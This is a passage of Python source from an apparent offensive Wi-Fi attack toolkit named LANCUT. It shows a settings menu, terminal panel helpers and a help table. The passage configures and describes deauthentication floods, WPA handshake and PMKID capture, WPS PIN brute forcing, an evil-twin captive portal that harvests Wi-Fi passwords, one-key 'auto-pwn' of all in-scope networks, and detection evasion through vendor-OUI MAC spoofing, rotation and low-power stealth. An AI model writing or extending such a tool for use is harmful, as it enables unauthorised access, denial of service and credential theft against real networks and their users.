             f"  {NEON_CYAN}3{RESET} Clear all   {NEON_CYAN}b{RESET} back")
        _bot()
        c = ask("choice", default="b").strip().lower()
        path = _test_vault_path(state)
        if c in ("", "b"):
            return
        if c == "1":
            pw = ask("test PSK to add (8-63 chars)", default="").strip()
            if 8 <= len(pw) <= 63:
                try:
                    with open(path, "a", encoding="utf-8") as fh:
                        fh.write(pw + "\n")
                    ok("added — tried first on the next crack.")
                except OSError as e:
                    warn(f"couldn't write the vault: {e}")
            else:
                warn("a WPA PSK must be 8-63 characters.")
            ask("press Enter", default="")
        elif c == "2":
            n = ask_int("length (8-63)", 8, 63, default=16)
            alpha = string.ascii_letters + string.digits
            pw = "".join(secrets.choice(alpha) for _ in range(n))
            try:
                with open(path, "a", encoding="utf-8") as fh:
                    fh.write(pw + "\n")
            except OSError as e:
                warn(f"couldn't write the vault: {e}")
                ask("press Enter", default="")
                continue
            ok(f"generated + stored: {BOLD}{pw}{RESET}")
            info("SET THIS as your test network's PSK — the cracker will then "
                 "recover it instantly, proving the chain end-to-end.")
            if (shutil.which("wl-copy") or shutil.which("xclip")
                    or shutil.which("xsel")) and ask(
                    "copy to clipboard? [Y/n]", default="y").lower().startswith("y"):
                clipboard_copy(pw)
            ask("press Enter", default="")
        elif c == "3":
            if ask("clear ALL test PSKs? [y/N]",
                   default="n").lower().startswith("y"):
                try:
                    os.remove(path)
                except OSError:
                    pass
                ok("vault cleared.")
            ask("press Enter", default="")


def _set_automation(state):
    """One discoverable home for every automation + attack-accelerator toggle, so
    none of them live only in Crack Lab or a sub-prompt. Persists on exit."""
    def onoff(k):
        return f"{NEON_GREEN}ON{RESET}" if state.get(k) else f"{GHOST}off{RESET}"
    while True:
        _clear_screen()
        _top()
        _row(f"{NEON_PINK}{BOLD}⚙ AUTOMATION & ATTACK{RESET}",
             f"{GHOST}hands-off helpers{RESET}")
        _sep()
        _row(f"{NEON_CYAN}1{RESET} Auto-crack new captures", onoff("auto_crack"))
        _row(f"{GHOST}   crack the instant a capture lands — no prompt{RESET}")
        _row(f"{NEON_CYAN}2{RESET} Auto-resume at launch", onoff("auto_resume"))
        _row(f"{GHOST}   continue an interrupted hashcat crack on startup{RESET}")
        _row(f"{NEON_CYAN}3{RESET} Auto-range profile", onoff("auto_range"))
        _row(f"{GHOST}   pick the range profile from what's on air each scan{RESET}")
        _row(f"{NEON_CYAN}4{RESET} Hashcat brain", onoff("hc_brain"))
        _row(f"{GHOST}   skip already-tried candidates across runs (faster){RESET}")
        _row(f"{NEON_CYAN}5{RESET} Remote GPU host",
             f"{NEON_PURPLE}{state.get('remote_host') or 'none'}{RESET}")
        _row(f"{GHOST}   user@host of a beefier box to offload cracking to{RESET}")
        _row(f"{NEON_CYAN}6{RESET} Lab test-vault",
             f"{NEON_PURPLE}{len(_test_vault_psks(state))} PSK(s){RESET}")
        _row(f"{GHOST}   your test networks' PSKs — tried FIRST (lab validation){RESET}")
        _sep()
        _row(f"{GHOST}attack flows (in the panel): {RESET}"
             f"{NEON_CYAN}b{RESET}{GHOST} crack-all · {RESET}"
             f"{NEON_CYAN}y{RESET}{GHOST} auto-pwn / campaign · {RESET}"
             f"{NEON_CYAN}5{RESET}{GHOST} PMKID / farm · {RESET}"
             f"{NEON_CYAN}e{RESET}{GHOST} evil-twin / KARMA · {RESET}"
             f"{NEON_CYAN}p{RESET}{GHOST} WPS{RESET}")
        _row(f"{NEON_CYAN}b{RESET} back")
        _bot()
        p = ask("toggle 1-6 (blank = back)", default="").strip().lower()
        if p in ("", "b"):
            save_settings(state)
            return
        if p == "6":
            _manage_test_vault(state)
            continue
        if p == "1":
            state["auto_crack"] = not state.get("auto_crack")
        elif p == "2":
            state["auto_resume"] = not state.get("auto_resume")
        elif p == "3":
            state["auto_range"] = not state.get("auto_range")
        elif p == "4":
            if not state.get("hc_brain"):
                if shutil.which("hashcat") and _brain_start():
                    _brain_stop()              # probe only — confirm support
                    state["hc_brain"] = True
                    ok("hashcat brain ENABLED")
                else:
                    warn("this hashcat build can't start a brain server — left off.")
                    ask("press Enter", default="")
            else:
                state["hc_brain"] = False
                info("hashcat brain disabled.")
        elif p == "5":
            state["remote_host"] = ask(
                "remote GPU SSH target (user@host, blank = none)",
                default=state.get("remote_host", "")).strip()
        save_settings(state)


def do_settings(state):
    """Full customization submenu. Key '.' toggles an exact one-line description
    under every setting (SETTINGS_HELP); default view stays compact."""
    while True:
        _clear_screen()
        show_desc = bool(state.get("settings_desc"))

        def _desc(k):
            # Honest per-setting detail line, only when descriptions are toggled on.
            if show_desc and k in SETTINGS_HELP:
                for _ln in _wrap(SETTINGS_HELP[k][1], PANEL_W - 10):
                    _row(f"{GHOST}       ↳ {_ln}{RESET}")
        band_name = {"bg": "2.4GHz", "a": "5GHz", "abg": "2.4+5GHz", "6": "6GHz", "all": "2.4+5+6GHz"}.get(
            state["band"], "2.4GHz")
        rp = current_range_profile(state)
        rp_label = (RANGE_PROFILES[rp]["label"] if rp in RANGE_PROFILES
                    else "custom (hand-tuned)")
        _top()
        _row(f"{NEON_PINK}{BOLD}⚙ SETTINGS{RESET}",
             f"{GHOST}customize LANCUT{RESET}")
        _sep()
        _row(f"{NEON_PINK}▌ RANGE & REACH{RESET}",
             f"{GHOST}one knob below sets it all{RESET}")
        _row(f"{NEON_CYAN}R{RESET} {BOLD}Range profile{RESET} "
             f"{GHOST}← easy{RESET}",
             f"{NEON_GREEN}{rp_label}{RESET}")
        _desc("r")
        _row(f"{GHOST}  d{RESET} Regulatory domain {GHOST}(unlock channels){RESET}",
             f"{NEON_PURPLE}{state['reg_domain'] or 'default'}{RESET}")
        _desc("d")
        _row(f"{GHOST}  m{RESET} Max-range TX boost",
             f"{(NEON_GREEN+'on') if state['range_boost'] else (GHOST+'off')}"
             f"{RESET}")
        _desc("m")
        _row(f"{GHOST}  p{RESET} Sweep passes {GHOST}(catch weak APs){RESET}",
             f"{NEON_PURPLE}{state['scan_passes']}×{RESET}")
        _desc("p")
        _row(f"{GHOST}  4{RESET} Scan duration",
             f"{NEON_PURPLE}{state['scan_secs']}s{RESET}")
        _desc("4")
        _row(f"{GHOST}  5{RESET} Per-channel dwell",
             f"{NEON_PURPLE}{state['dwell']}s{RESET}")
        _desc("5")
        _row(f"{GHOST}  6{RESET} Active discovery {GHOST}(probe distant){RESET}",
             f"{(NEON_GREEN+'on') if state['active'] else (GHOST+'off')}{RESET}")
        _desc("6")
        _sep()
        _row(f"{NEON_PINK}▌ CAPTURE & ATTACK{RESET}")
        _row(f"{NEON_CYAN}7{RESET} Capture timeout",
             f"{NEON_PURPLE}{state['cap_timeout']}s{RESET}")
        _desc("7")
        _row(f"{NEON_CYAN}8{RESET} Deauth bursts/round",
             f"{NEON_PURPLE}{state['deauth_burst']}{RESET}")
        _desc("8")
        _row(f"{NEON_CYAN}l{RESET} WPS anti-lock delay",
             f"{NEON_PURPLE}{state['wps_pin_delay']}s between PINs{RESET}")
        _desc("l")
        _autos = sum(1 for k in ("auto_crack", "auto_resume", "auto_range",
                                 "hc_brain") if state.get(k)) \
            + (1 if state.get("remote_host") else 0)
        _row(f"{NEON_CYAN}u{RESET} Automation & attack {GHOST}(auto-crack · brain · "
             f"auto-range · remote GPU…){RESET}",
             f"{(NEON_GREEN+str(_autos)+' on') if _autos else (GHOST+'all off')}"
             f"{RESET}")
        _sep()
        _row(f"{NEON_PINK}▌ GENERAL · OPSEC{RESET}")
        _row(f"{NEON_CYAN}1{RESET} Theme {GHOST}(colors){RESET}",
             f"{NEON_PURPLE}{state['theme']}{RESET}")
        _desc("1")
        _row(f"{NEON_CYAN}v{RESET} Panel layout {GHOST}(shape){RESET}",
             f"{NEON_PURPLE}{state.get('layout', 'classic')}{RESET}")
        _desc("v")
        _row(f"{GHOST}  w{RESET} Layout width {GHOST}(frameless){RESET}",
             f"{NEON_PURPLE}{state.get('layout_width', LAY_W)} cols{RESET}")
        _desc("w")
        _row(f"{GHOST}  y{RESET} Density",
             f"{NEON_PURPLE}{state.get('density', 'comfortable')}{RESET}")
        _desc("y")
        _row(f"{GHOST}  t{RESET} Show targets block",
             f"{(NEON_GREEN+'on') if state.get('show_targets', True) else (GHOST+'off')}"
             f"{RESET}")
        _desc("t")
        _row(f"{GHOST}  o{RESET} Show OPSEC row {GHOST}(forced if MAC exposed){RESET}",
             f"{(NEON_GREEN+'on') if state.get('show_opsec', True) else (GHOST+'off')}"
             f"{RESET}")
        _desc("o")
        _row(f"{NEON_CYAN}2{RESET} Scan band",
             f"{NEON_PURPLE}{band_name}{RESET}")
        _desc("2")
        _row(f"{NEON_CYAN}3{RESET} Boot animation",
             f"{(NEON_GREEN+'on') if state['animate'] else (GHOST+'off')}{RESET}")
        _desc("3")
        _row(f"{NEON_CYAN}9{RESET} Output directory",
             f"{GHOST}…{state['workdir'][-20:]}{RESET}")
        _desc("9")
        _row(f"{NEON_CYAN}k{RESET} Randomize MAC {GHOST}(OPSEC){RESET}",
             f"{(NEON_GREEN+'on') if state['random_mac'] else (RED+'OFF — real MAC')}"
             f"{RESET}")
        _desc("k")
        _row(f"{GHOST}  e{RESET} MAC spoof style",
             f"{NEON_GREEN if state.get('mac_vendor', True) else NEON_PURPLE}"
             f"{'real vendor OUI (blend in)' if state.get('mac_vendor', True) else 'locally-admin 02:..'}{RESET}")
        _desc("e")
        _row(f"{GHOST}  f{RESET} MAC rotation",
             f"{NEON_PURPLE}{'per-scan' if state.get('mac_rotate') == 'scan' else 'off'}{RESET}")
        _desc("f")
        _row(f"{GHOST}  g{RESET} Timing jitter {GHOST}(less scriptable){RESET}",
             f"{(NEON_GREEN+'on') if state.get('jitter', True) else (GHOST+'off')}{RESET}")
        _desc("g")
        _row(f"{GHOST}  i{RESET} TX-stealth {GHOST}(low power, quiet){RESET}",
             f"{(NEON_GREEN+'on') if state.get('tx_stealth', False) else (GHOST+'off')}{RESET}")
        _desc("i")
        _sep()
        _row(f"{NEON_PINK}▌ NAVIGATION{RESET}",
             f"{GHOST}how you drive the panel{RESET}")
        _nav_on = state.get("nav", "hybrid") != "classic"
        _row(f"{NEON_CYAN}a{RESET} Navigation mode",
             f"{NEON_GREEN if _nav_on else NEON_PURPLE}"
             f"{'hybrid — arrows+mouse+keys' if _nav_on else 'classic — type a key'}{RESET}")
        _desc("a")
        _row(f"{GHOST}  h{RESET} Mouse {GHOST}(click a row to run){RESET}",
             f"{(NEON_GREEN+'on') if state.get('nav_mouse', True) else (GHOST+'off')}"
             f"{RESET}" + ("" if _nav_on else f" {GHOST}(hybrid only){RESET}"))
        _desc("h")
        _row(f"{GHOST}  x{RESET} Arrow keys / wheel {GHOST}(move highlight){RESET}",
             f"{(NEON_GREEN+'on') if state.get('nav_arrows', True) else (GHOST+'off')}"
             f"{RESET}" + ("" if _nav_on else f" {GHOST}(hybrid only){RESET}"))
        _desc("x")
        _sep()
        _row(f"{NEON_CYAN}.{RESET} {'Hide' if show_desc else 'Explain'} "
             f"settings {GHOST}(what each does){RESET}",
             f"{(NEON_GREEN+'descriptions on') if show_desc else (GHOST+'off')}{RESET}")
        _row(f"{NEON_CYAN}0{RESET} Reset to defaults   "
             f"{NEON_CYAN}b{RESET} Back to panel")
        _bot()
        pick = ask("settings", default="b").strip().lower()
        if pick == ".":
            state["settings_desc"] = not show_desc
            continue

        if pick == "r":
            _set_range_profile(state)
        elif pick == "u":
            _set_automation(state)
        elif pick == "1":
            _set_theme(state)
        elif pick == "v":
            _set_layout(state)
        elif pick == "w":
            state["layout_width"] = ask_int(
                "frameless layout width in columns (40-100; classic HUD is fixed)",
                40, 100, default=state.get("layout_width", LAY_W))
            ok(f"layout width → {state['layout_width']} cols")
        elif pick == "y":
            state["density"] = ("compact" if state.get("density", "comfortable")
                                == "comfortable" else "comfortable")
            ok(f"density → {state['density']}")
        elif pick == "t":
            state["show_targets"] = not state.get("show_targets", True)
            ok(f"targets block → {'on' if state['show_targets'] else 'off'}")
        elif pick == "o":
            state["show_opsec"] = not state.get("show_opsec", True)
            if not state["show_opsec"]:
                warn("OPSEC row hidden — but it is FORCED back on whenever your "
                     "real MAC is actually exposed, so a dangerous state is never "
                     "hidden.")
                ask("press Enter", default="")
            else:
                ok("OPSEC row → on")
        elif pick == "2":
            _set_band(state)
        elif pick == "3":
            state["animate"] = not state["animate"]
        elif pick == "4":
            state["scan_secs"] = ask_int("scan duration (10-300)", 10, 300,
                                         default=state["scan_secs"])
        elif pick == "5":
            state["dwell"] = ask_int("seconds per channel (2-60)", 2, 60,
                                     default=state["dwell"])
        elif pick == "6":
            state["active"] = not state["active"]
        elif pick == "7":
            state["cap_timeout"] = ask_int("capture timeout (15-600)", 15, 600,
                                           default=state["cap_timeout"])
        elif pick == "8":
            state["deauth_burst"] = ask_int("deauth bursts per round (1-256)",
                                            1, 256, default=state["deauth_burst"])
        elif pick == "9":
            newdir = ask("output directory", default=state["workdir"])
            try:
                os.makedirs(newdir, exist_ok=True)
                state["workdir"] = os.path.abspath(newdir)
                ok(f"output → {state['workdir']}")
            except OSError as e:
                warn(f"can't use that directory: {e}")
            ask("press Enter", default="")
        elif pick == "m":
            state["range_boost"] = not state["range_boost"]
            if state["range_boost"]:
                warn("max-range raises TX power and can unlock extra channels — "
                     "LOUDER and more detectable on air. Applied on the next "
                     "scan.")
                ask("press Enter", default="")
        elif pick == "d":
            dom = ask("regulatory domain (2-letter country, blank = default)",
                      default=state["reg_domain"]).strip().upper()
            state["reg_domain"] = dom if re.fullmatch(r"[A-Z]{2}", dom) else ""
            ok(f"regulatory domain → {state['reg_domain'] or 'default'}")
        elif pick == "p":
            state["scan_passes"] = ask_int("sweep passes per scan (1-10)", 1, 10,
                                           default=state["scan_passes"])
        elif pick == "k":
            state["random_mac"] = not state["random_mac"]
            info("MAC randomization takes effect next time the panel starts "
                 "monitor mode (a running session keeps its current MAC).")
            ask("press Enter", default="")
        elif pick == "e":
            state["mac_vendor"] = not state.get("mac_vendor", True)
            if state["mac_vendor"]:
                ok("MAC spoof style → real vendor OUI (blends in; a WIDS can't "
                   "flag it as obviously randomized)")
            else:
                ok("MAC spoof style → locally-administered 02:.. (honest, but "
                   "visibly randomized)")
            info("applies to the next spoof (new identity 'j', per-scan rotation, "
                 "or next launch).")
            ask("press Enter", default="")
        elif pick == "f":
            state["mac_rotate"] = ("off" if state.get("mac_rotate") == "scan"
                                   else "scan")
            ok(f"MAC rotation → {'per-scan' if state['mac_rotate'] == 'scan' else 'off'}")
        elif pick == "g":
            state["jitter"] = not state.get("jitter", True)
            ok(f"timing jitter → {'on' if state['jitter'] else 'off'}")
        elif pick == "i":
            state["tx_stealth"] = not state.get("tx_stealth", False)
            if state["tx_stealth"]:
                warn("TX-stealth clamps transmit power LOW for the next monitor "
                     "session — quieter, but shorter reach. It overrides Max-range "
                     "boost.")
            ok(f"TX-stealth → {'on' if state['tx_stealth'] else 'off'}")
            ask("press Enter", default="")
        elif pick == "a":
            state["nav"] = ("classic" if state.get("nav", "hybrid") != "classic"
                            else "hybrid")
            if state["nav"] == "hybrid" and not _nav_available():
                warn("hybrid nav needs a real terminal — this session will use "
                     "typed keys regardless, but the setting is saved.")
            ok(f"navigation → {state['nav']}")
            ask("press Enter", default="")
        elif pick == "h":
            state["nav_mouse"] = not state.get("nav_mouse", True)
            ok(f"mouse navigation → {'on' if state['nav_mouse'] else 'off'}")
        elif pick == "x":
            state["nav_arrows"] = not state.get("nav_arrows", True)
            ok(f"arrow-key navigation → {'on' if state['nav_arrows'] else 'off'}")
        elif pick == "l":
            state["wps_pin_delay"] = ask_int(
                "seconds between WPS PIN tries (higher = less lockout risk, "
                "0 = fastest, 0-60)", 0, 60, default=state["wps_pin_delay"])
        elif pick == "0":
            state.update(DEFAULT_SETTINGS)
            set_theme(state["theme"])
            ok("settings reset to defaults")
            ask("press Enter", default="")
        elif pick in ("b", ""):
            if save_settings(state):
                ok(f"settings saved → {DIM}{CONFIG_PATH}{RESET}")
            return


# ─── panel helpers ───────────────────────────────────────────────────────────
_ANSI = re.compile(r"\033\[[0-9;]*m")
PANEL_W = 64


def _vlen(s):
    """Visible length of a string, ignoring ANSI color codes."""
    return len(_ANSI.sub("", s))


_FRAME = NEON_PURPLE   # border color (kept in sync by set_theme)


def _top(title="", right=""):
    """Top frame. With a title/right it draws a HUD-style titled border:
    ╔═[ TITLE ]════…════[ right ]═╗  (visual only — no data)."""
    if not title and not right:
        print(f"{_FRAME}  ╔{'═' * PANEL_W}╗{RESET}")
        return
    if title:
        lt = (f"{_FRAME}═[ {RESET}{NEON_PINK}{BOLD}{title}{RESET}"
              f"{_FRAME} ]{RESET}")
        lt_vis = len(title) + 5
    else:
        lt, lt_vis = "", 0
    if right:
        rt = f"{_FRAME}[ {RESET}{right}{_FRAME} ]═{RESET}"
        rt_vis = _vlen(right) + 5
    else:
        rt, rt_vis = "", 0
    fill = max(0, PANEL_W - lt_vis - rt_vis)
    print(f"{_FRAME}  ╔{RESET}{lt}{_FRAME}{'═' * fill}{RESET}{rt}{_FRAME}╗{RESET}")


def _bot():
    print(f"{_FRAME}  ╚{'═' * PANEL_W}╝{RESET}")


def _sep():
    print(f"{_FRAME}  ╟{GRID}{'─' * PANEL_W}{_FRAME}╢{RESET}")


def _row(left="", right=""):
    """Print one framed row with optional left- and right-aligned text."""
    gap = PANEL_W - 2 - _vlen(left) - _vlen(right)
    line = f" {left}{' ' * max(1, gap)}{right} "
    # pad to exact width in case of overflow
    line += " " * max(0, PANEL_W - _vlen(line))
    print(f"{_FRAME}  ║{RESET}{line}{_FRAME}║{RESET}")


def _bar_row(label, hint=""):
    """A hacker section tab: gradient block + label + a heavy rule filling the
    row, with the hint in brackets on the right. (Visual only — same data.)"""
    block = f"{_FRAME}▐{NEON_PINK}▓{NEON_CYAN}▒{RESET}"          # vis 3
    lbl = f"{NEON_CYAN}{BOLD}{label}{RESET}"
    hint_s = f"{GHOST}[ {hint} ]{RESET}" if hint else ""
    hint_vis = (len(hint) + 4) if hint else 0
    rule_len = max(0, PANEL_W - 2 - 3 - 1 - len(label) - 1 - hint_vis - 2)
    rule = f"{GRID}{'═' * rule_len}{RESET}" if rule_len else ""
    _row(f"{block} {lbl} {rule}", hint_s)


def _sig_level(p):
    """dBm → 1..5 phone-style signal bars (typical Wi-Fi scale)."""
    if p >= -50:
        return 5
    if p >= -60:
        return 4
    if p >= -70:
        return 3
    if p >= -80:
        return 2
    return 1


def _sig_color(p):
    """Strength colour shared by the bars and the dBm readout."""
    return NEON_GREEN if p >= -60 else NEON_YELLOW if p >= -75 else RED


def _signal_bars(power):
    """A 5-bar phone-style signal meter: the rising ramp ▁▂▄▆█, lit up to the
    strength level in its colour, the rest dim. Distinct across the whole range
    (-50 strong … -85 weak). (Visual only — same data.)"""
    heights = "▁▂▄▆█"
    try:
        p = int(str(power))
    except (ValueError, TypeError):
        return f"{GHOST}{heights}{RESET}"
    level = _sig_level(p)
    # lit cells rise ▁▂▄▆█ in the strength colour; unlit cells drop to a dim
    # floor so strength reads by BOTH bar count and colour (robust without colour).
    lit = f"{_sig_color(p)}{heights[:level]}{RESET}"
    floor = f"{GHOST}{'▁' * (5 - level)}{RESET}" if level < 5 else ""
    return lit + floor


def _dbm(power, width=4):
    """A right-aligned dBm readout, coloured by strength (— when unknown)."""
    try:
        p = int(str(power))
    except (ValueError, TypeError):
        return f"{GHOST}{'—':>{width}}{RESET}"
    return f"{_sig_color(p)}{str(p):>{width}}{RESET}"


# ─── detailed per-function help (so you know EXACTLY what each does) ──────────
# key → (title, does, how, needs, opsec). Plain text; do_help renders + wraps it.
FUNC_HELP = {
    "4": ("Card check",
          "Full capability audit of your adapter — driver, monitor mode, bands, "
          "channels and packet injection — so you know exactly what it can do "
          "before you rely on it.",
          "Runs the same real checks every time: resolves the phy and driver, "
          "confirms monitor mode, lists supported bands/channels, and tests "
          "injection across several channels. The result drives which attacks "
          "the menu lights up.",
          "A wireless adapter in monitor mode (root).",
          "The injection test transmits a few probe frames, so it is not fully "
          "silent; everything else it reports is read-only."),
    "i": ("What I need",
          "An honest requirements board: what works on THIS card/tool setup right "
          "now, what's blocked, and the exact adapter or package that unlocks "
          "each blocked thing. Reads only real detection — never guesses.",
          "Driven by the SAME live model the menu greys out from, so it can't "
          "disagree with the panel: lists every lit action as 'works now' and "
          "every greyed one as 'blocked' with the real reason. If injection "
          "isn't working it names real Linux-injecting chipsets; if a tool is "
          "missing it gives the install command.",
          "Nothing — works offline too.",
          "Informational only — reads your card/tools, transmits nothing."),
    "m": ("Channel map",
          "A spectrum picture from your last scan: every channel in use, its "
          "band, how many APs sit there, how many are crackable, how many "
          "clients, the strongest signal, and a congestion bar — so you can see "
          "where your targets cluster and which channel to park a capture on.",
          "Buckets the scanned APs by real band + channel (band_of — never a 6 "
          "GHz guess), counts crackable ones via classify_security, flags DFS "
          "and clean 2.4 GHz channels, and points at the channel with the most "
          "crackable targets and the most clients.",
          "A prior scan (run Scan first). Works offline on saved results.",
          "Read-only — reads the last scan, transmits nothing."),
    "b": ("Crack all",
          "One pass that cracks EVERY visible, in-scope, WPA/WPA2-PSK network "
          "you already have a capture for — offline, no transmission. The "
          "recover-everything button for the whole map.",
          "Finds each crackable in-scope AP, matches it to an existing capture "
          "(by BSSID tag, then a real handshake scan), skips anything already in "
          "the potfile, and runs the smart best-first pipeline on the rest. "
          "Honestly lists targets that still need a capture — it never fakes a "
          "key and excludes WEP / WPA3-SAE / Enterprise / Open (not offline-PSK).",
          "A cracking engine (hashcat or aircrack-ng) and at least one capture.",
          "Offline — cracks saved captures on your GPU/CPU, transmits nothing."),
    "8": ("List captures",
          "Shows the saved .cap / .pcapng capture files in your working "
          "directory, with sizes, so you can see what you have to crack.",
          "Reads the workdir and lists every capture file on disk — no network "
          "activity at all.",
          "Nothing — works offline.",
          "Local only — reads files, transmits nothing."),
    "w": ("Wordlists",
          "Browse the password lists available on disk for cracking, with their "
          "sizes, so you can pick the right one for a job.",
          "Scans the common wordlist locations and your own, listing each list "
          "and how big it is. Pair a small high-probability list for a quick "
          "pass with a big rockyou-class list for a deep pass.",
          "Nothing — works offline.",
          "Local only — reads files, transmits nothing."),
    "s": ("Settings",
          "Tune the panel — range profile, bands, capture/attack timeouts, MAC "
          "randomization and other OPSEC, plus the look (theme, layout, width, "
          "density).",
          "Opens the settings menu, grouped into RANGE & REACH, CAPTURE & ATTACK "
          "and GENERAL · OPSEC. Changes are saved to your config and reload on "
          "next launch; the OPSEC guardrail keeps a real exposed MAC always "
          "visible.",
          "Nothing — works offline.",
          "Configuration only — transmits nothing by itself (but Max range and "
          "Active discovery make other actions louder when enabled)."),
    "e": ("Evil Twin",
          "Clones the target AP on an open rogue AP, lures its clients to a "
          "captive portal, validates the typed Wi-Fi password against the real "
          "handshake, and auto-connects you to the real network to confirm.",
          "hostapd hosts the twin, dnsmasq serves DHCP/DNS, iptables redirects "
          "everything to a built-in captive portal; a continuous deauth pushes "
          "clients over; every password entry is checked with aircrack-ng against "
          "the captured handshake, so only the REAL key succeeds. On success it "
          "saves the key and connects via nmcli.",
          "Injection + AP-mode card (ideally a 2nd radio for deauth), hostapd, "
          "dnsmasq, iptables, aircrack-ng, and a captured handshake. NOT possible "
          "on the RX-only RTL8821CE.",
          "The loudest attack there is — a rogue AP plus sustained deauth, fully "
          "visible on air and the single most detectable thing you can do."),
    "u": ("Inspect target",
          "Full intelligence on one network — vendor, band, cipher/auth, PMF, "
          "client count — plus a card-aware recommended attack path.",
          "Reads the latest scan and runs the real security classifier, then "
          "recommends the next step from the target's security and whether your "
          "card can inject.",
          "A prior scan.",
          "Passive — reads existing data, transmits nothing."),
    "n": ("Noise map",
          "Rates how loud every function is on air — silent, quiet, noisy or "
          "loud — so you know what transmits before you run it.",
          "Groups every action by its real RF footprint, live-aware: the rating "
          "changes with your card's injection ability and the Active-discovery "
          "setting. Pick any key for the exact reason.",
          "Nothing — works offline too.",
          "Informational only — reading it transmits nothing."),
    "j": ("New identity",
          "Rolls a fresh spoofed MAC on the live monitor interface right now, so "
          "successive activity can't be tied to one hardware identity.",
          "Generates a new address — a REAL vendor OUI by default (you look like "
          "one more phone/laptop), or a locally-administered 02:.. address — and "
          "applies it to the running monitor interface, verifying it took.",
          "A live monitor session and a driver that allows MAC changes.",
          "Transmits nothing by itself; it changes how you appear when you DO "
          "transmit. If the driver refuses, your MAC is unchanged and the panel "
          "says so — never faked."),
    "k": ("Panic / kill-switch",
          "One action to abort everything: stops every running capture/attack, "
          "restores your real MAC and managed mode, and exits immediately.",
          "Signals the known RF tools by exact name (aireplay-ng, airodump-ng, "
          "hcxdumptool, reaver, bully, hostapd, dnsmasq …), tears down monitor "
          "mode and puts the card's real MAC back, then quits. Every step is "
          "reported exactly as it happened — if a tool wasn't running, it says so.",
          "Nothing — always available (even offline).",
          "Cuts exposure fast; the teardown itself transmits nothing beyond the "
          "normal interface restore."),
    "1": ("Scan networks",
          "Maps every Wi-Fi network and connected client around you.",
          "Listens with airodump-ng and lists APs with signal, channel, "
          "encryption and client count. The foundation for everything else.",
          "A wireless adapter in monitor mode.",
          "Passive — receive only, transmits nothing."),
    "f": ("Switch adapter",
          "Hot-swap to another plugged-in radio mid-session, without restarting "
          "the panel.",
          "Ranks your other adapters best-first, brings the chosen one up in "
          "monitor mode FIRST, and only then tears down the old one — a failed "
          "switch leaves you on the working card. Re-tests injection and "
          "re-probes capabilities so the whole panel follows the new radio.",
          "Two or more radios + root.",
          "Quiet — only the new card's brief injection test transmits."),
    "z": ("Silent capture",
          "Max-OPSEC: catch ONE target's handshake with zero transmission, "
          "then crack it offline. Works on every vendor.",
          "Sits on the chosen AP and waits for a device to (re)connect "
          "naturally — no deauth, no probes — then runs the smart crack.",
          "Monitor mode + a wordlist to crack against.",
          "Passive — the AP never sees you."),
    "a": ("Auto-attack",
          "One key: acquire a capture then crack it, end to end.",
          "Picks the best method for your card — active deauth+PMKID if it can "
          "inject, passive capture if it can't — then runs the crack pipeline.",
          "Monitor mode; hashcat/aircrack to crack.",
          "Adapts: active (loud) or passive (silent) to match the card."),
    "2": ("Capture handshake",
          "Grab one AP's 4-way WPA handshake to crack offline.",
          "On an injecting card it deauths a client to force a fast reconnect; "
          "on a receive-only card it waits passively for a natural reconnect.",
          "Monitor mode; injection for the deauth (fast) path.",
          "Deauth path is loud; passive path is silent."),
    "3": ("Deauth",
          "Forcibly disconnect a client, an AP, or a whole area.",
          "Sends 802.11 deauthentication frames so clients drop (and reconnect, "
          "which is how you catch a handshake). Also a straight denial action.",
          "INJECTION — frames are transmitted. Dead on a non-injecting card.",
          "Loud and very visible to the AP / any monitoring."),
    "5": ("PMKID capture",
          "Clientless key material — pull a hash straight from the AP.",
          "hcxdumptool associates with the AP to solicit the PMKID (RSN) hash, "
          "which cracks like a handshake. No client needed.",
          "INJECTION — it transmits to the AP. Needs hcxdumptool/hcxtools.",
          "Active — the AP sees the association attempts."),
    "p": ("WPS attack",
          "Recover the Wi-Fi password via the router's WPS PIN.",
          "OFFLINE (best OPSEC): Pixie-Dust cracks the PIN from one exchange. "
          "ONLINE: tries known + computed + database PINs, then full brute. "
          "Full vendor arsenal (ComputePIN, D-Link, ASUS, EasyBox, Arcadyan, "
          "536-OUI DB). reaver→bully auto-fallback.",
          "INJECTION — every PIN is sent to the router. Needs reaver/bully.",
          "Even 'offline' Pixie sends ONE exchange; online PINs are loud + "
          "risk a WPS lockout. WPS can never be fully silent."),
    "x": ("Smart crack",
          "Fastest route from a capture to the password.",
          "Staged hashcat pipeline: profile wordlist → rules → digit/vendor "
          "masks → big wordlist → wordlist×rules, stopping on the first hit, "
          "reusing the potfile. GPU-accelerated when available.",
          "A capture (.cap/.hc22000) + hashcat (or aircrack).",
          "Offline — nothing on air."),
    "g": ("Forge wordlist",
          "Build a tailored wordlist from a target's profile (CUPP-style).",
          "Answers about the owner/business (names, dates, pets, numbers) → a "
          "priority-ordered list with leetspeak, combos and date/number "
          "expansion. Cracks human-chosen passwords a generic list misses.",
          "Nothing — works fully offline.",
          "Offline."),
    "v": ("Verify capture",
          "Check whether a capture is actually crackable before you rely on it.",
          "Inspects the .cap/.pcapng for a complete handshake or a PMKID so you "
          "don't waste hours on a half-capture.",
          "hcxtools / aircrack.",
          "Offline."),
    "6": ("Convert → hashcat",
          "Turn a raw capture into a GPU-ready .hc22000 hash file.",
          "hcxpcapngtool extracts the handshake/PMKID into hashcat mode 22000.",
          "hcxtools (hcxpcapngtool).",
          "Offline."),
    "r": ("Results",
          "Every Wi-Fi key you've recovered this session.",
          "Reads cracked keys from the hashcat potfile AND WPS recoveries, with "
          "the source of each.",
          "Nothing.",
          "Offline."),
    "o": ("Report",
          "Export a clean txt + CSV deliverable.",
          "Operator, scope, networks observed, captures collected and every "
          "recovered key — ready to hand to a client.",
          "Nothing.",
          "Offline."),
    "c": ("Scope",
          "Lock the panel to only the targets you choose.",
          "Set allowed ESSIDs/BSSIDs; out-of-scope APs are blocked (with an "
          "override prompt) across attacks, so you never light up a network you "
          "didn't mean to touch.",
          "Nothing.",
          "N/A."),
    "y": ("Auto-pwn",
          "One key to recover the key for every in-scope, PSK-crackable AP: "
          "grab the best capture it can, strongest-signal target first, then "
          "crack everything in one batched pass.",
          "Per target, tries the fastest real path in order — WPS Pixie-Dust if "
          "WPS is unlocked and you can inject, then clientless PMKID (PMF-proof, "
          "no deauth), then a handshake (deauthed if the card injects, passive if "
          "not). Skips anything already recovered. Captured hashes crack in one "
          "shared hashcat pipeline that stops the moment each is found. Honest "
          "skip list; never fabricates a key.",
          "A live radio and a cracking engine (hashcat or aircrack-ng). A "
          "wordlist. Injection unlocks the PMKID/deauth/WPS fast paths.",
          "Adapts per target — PMKID/WPS/deauth are active and visible on air; "
